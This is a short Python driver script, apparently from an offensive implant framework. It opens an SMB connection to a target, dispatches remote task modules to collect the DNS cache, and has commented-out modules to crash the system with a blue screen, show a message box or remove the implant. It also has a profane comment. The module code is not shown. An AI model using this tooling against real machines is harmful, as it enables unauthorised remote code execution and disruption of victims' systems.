#!/usr/bin/env python3
# Author: Diego Garcia Iglesias (dgarcia - TNT)
from core.code_dispatcher import CodeDispatcher
from core.implant_connector import ImplantPipe
from core.auth_args import AuthArgparser

from commands import message_box, dns_cache, suicide, bsod

# YESSSS, WE FUCKING LOVE ALIEN TECHNOLOGY, BITCH

if __name__ == '__main__':
	auth_args = AuthArgparser()

	# Create an ImplantPipe instance and establish an SMB connection to the target
	implant_pipe    = ImplantPipe(auth_args)

	# Create a CodeDispatcher instance, used by the Task modules
	code_dispatcher = CodeDispatcher(implant_pipe, True)

	# Execute some code
	#bsod.init(code_dispatcher)
	#suicide.init(code_dispatcher)
	#message_box.init(code_dispatcher, 'DEV-TEST', 'Now everything works!')
	dns_cache.init(code_dispatcher)

	# Close the CodeDispatcher
	code_dispatcher.close_connection()

